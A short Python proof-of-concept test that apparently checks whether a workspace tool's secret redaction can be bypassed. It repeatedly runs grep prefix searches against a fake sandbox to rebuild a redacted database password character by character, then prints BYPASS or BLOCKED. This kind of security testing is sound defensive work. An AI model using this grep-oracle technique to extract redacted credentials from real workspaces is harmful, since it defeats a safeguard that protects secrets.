# Read-only recovery of a redacted value: grep returns a (redacted) hit only when the pattern matches, so a
# prefix search recovers the secret one character at a time without writing anything.
import asyncio, re, string, uuid
from aegis_sdlc.workspace.models import RepoPolicy
from aegis_sdlc.workspace.tools import WorkspaceTools
from tests.fakes.sandbox import FakeSandboxClient
from tests.workspace.conftest import TREE

async def main():
    sb = FakeSandboxClient(); wid = uuid.uuid4()
    await sb.create_workspace(wid); sb.seed(wid, TREE)
    tools = WorkspaceTools(sb, wid, RepoPolicy())
    shown = (await tools.read("src/settings.py")).content.splitlines()[0]
    known, calls = "", 0
    alphabet = string.ascii_letters + string.digits + "_-!@#$%^&*.+/="
    while True:
        for ch in alphabet + '"':
            calls += 1
            hits = await tools.grep('db_password = "' + re.escape(known + ch), glob="settings.py")
            if hits:
                break
        else:
            break
        if ch == '"':
            break
        known += ch
    if known == "hunter2hunter2":
        print(f"BYPASS: recovered redacted value {known!r} via {calls} grep calls (read shows {shown!r})")
    else:
        print(f"BLOCKED: got {known!r}")
    sb.close()
asyncio.run(main())
